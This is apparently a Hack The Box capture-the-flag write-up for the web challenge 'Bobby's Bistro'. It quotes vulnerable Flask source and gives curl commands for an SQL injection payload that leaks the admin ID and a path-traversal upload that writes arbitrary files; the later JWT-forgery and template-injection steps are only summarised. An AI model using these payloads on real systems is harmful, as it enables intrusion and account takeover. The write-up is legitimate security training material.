
# HTB — Bobby's Bistro (Medium)

> **Platform:** Hack The Box  
> **Challenge:** Bobby's Bistro  
> **Difficulty:** Medium  
> **Category:** Web  
> **Solved:** 30 December 2026  
> **Instance used during this write-up:** `154.57.164.77:44348`

## Summary

Bobby's Bistro is a Flask application with a chat feature, user profiles, and administrator announcements. The challenge can be solved by chaining several weaknesses:

1. SQL injection in the profile lookup exposes the administrator's user ID.
2. An unrestricted upload filename allows path traversal and arbitrary file writing.
3. The upload path can overwrite the application's public JWKS file.
4. The application trusts that JWKS when validating RS256 JWTs, allowing a forged administrator token signed with an attacker-controlled RSA key.
5. The administrator announcement endpoint passes user-controlled Markdown output into Chameleon's `PageTemplate`, resulting in server-side Python expression evaluation.
6. The template expression reads `/flag.txt`.

**Flag:**

```text
HTB{0c2f5f137XXXXXXXXXXXXXXXXXXXXXXX}
```

---

## 1. Reconnaissance

The supplied archive contained a Flask application. The most relevant files were:

- `app.py` — application routes and business logic.
- `auth.py` — JWT key generation and validation.
- `models.py` — SQLAlchemy models.
- `bot.py` — administrator bot behaviour.
- `templates/admin/index.pt` — administrator announcement form.
- `Dockerfile` — container build configuration.

The target was serving plain HTTP on the supplied port. HTTPS returned a TLS version error, so the target base URL was set to:

```bash
export BASE="http://154.57.164.77:44348"
```

The source showed that `/profile` used an unsafe SQL expression:

```python
user_data = (
    db.session.query(User).filter(text("token='{}'".format(token))).all()
)
```


```

The chat upload code also joined the supplied filename directly to the upload directory:

```python
attachments=UPLOADS_DIR + "/" + file.filename

if file.filename:
    file.save(UPLOADS_DIR + "/" + file.filename)
```

No filename normalization or path containment check was visible.

Finally, the administrator announcement route rendered Markdown output as a Chameleon page template:

```python
content = markdown.markdown(request.form.get("announcement"))

if content:
    for i in '$#{}"_.':
        content = content.replace(i, "")

tpl = PageTemplate(content)
res = tpl.render()
```

This was a potential server-side template injection point.

## 2. Register and log in

Create a normal account and save the authentication cookie:

```bash
USER="munna_$(date +%s)"
PASS="BistroTest_2026"

printf '[+] Username: %s\n' "$USER"

curl -sS -i -c /tmp/bobby.cookies -b /tmp/bobby.cookies \
  "$BASE/register" \
  --data-urlencode "username=$USER" \
  --data-urlencode "password=$PASS"

curl -sS -i -c /tmp/bobby.cookies -b /tmp/bobby.cookies \
  "$BASE/login" \
  --data-urlencode "username=$USER" \
  --data-urlencode "password=$PASS"
```

The login response set an `auth_token` cookie and redirected to `/chat`.

## 3. SQL injection — disclose the administrator user ID

The profile POST handler inserted the supplied `token` directly into a SQL expression. Sending the following value made the WHERE clause true for every row:

```text
' OR 1=1 -- 
```

Run:

```bash
curl -sS -b /tmp/bobby.cookies \
  -X POST "$BASE/profile" \
  --data-urlencode "token=' OR 1=1 -- " \
  -o /tmp/bobby-profile.html

grep -iE 'User ID:|Username:|Role:' /tmp/bobby-profile.html
```

The relevant row from the solved instance was:

```text
User ID: a9ed9e91-fe20-4b7f-bd45-9e37a6f05aee
Username: bobby_1c024004e61620f44221
Role: admin
```

There was also an account named `admin`, but its role was `chatter`. The privileged account was the randomly generated `bobby_...` account.

Save the administrator ID for the JWT step:

```bash
export ADMIN_ID="a9ed9e91-fe20-4b7f-bd45-9e37a6f05aee"
```

> **Instance note:** The administrator username and UUID are generated at application startup. They may be different when a new challenge instance is launched. Re-run the SQL injection and use the ID returned by that instance.


## 4. Confirm arbitrary file write with upload path traversal

The application stored uploaded files using the client-supplied filename. A harmless probe confirmed that `../` components were not removed:

```bash
echo "BISTRO_UPLOAD_TEST" > /tmp/bistro-probe.txt

curl -sS -i -b /tmp/bobby.cookies \
  -F 'message=upload test' \
  -F 'attachment=@/tmp/bistro-probe.txt;filename=../static/bistro-probe.txt' \
  "$BASE/api/chat-messages"
```

The uploaded file was then accessible from the static directory:

```bash
curl -i "$BASE/static/bistro-probe.txt"
```

The response contained:

```text
BISTRO_UPLOAD_TEST
```

This confirmed that the upload path could escape the uploads directory. The same issue could be used to overwrite the application's static JWKS file at:

```text
static/.well-known/jwks.json
```

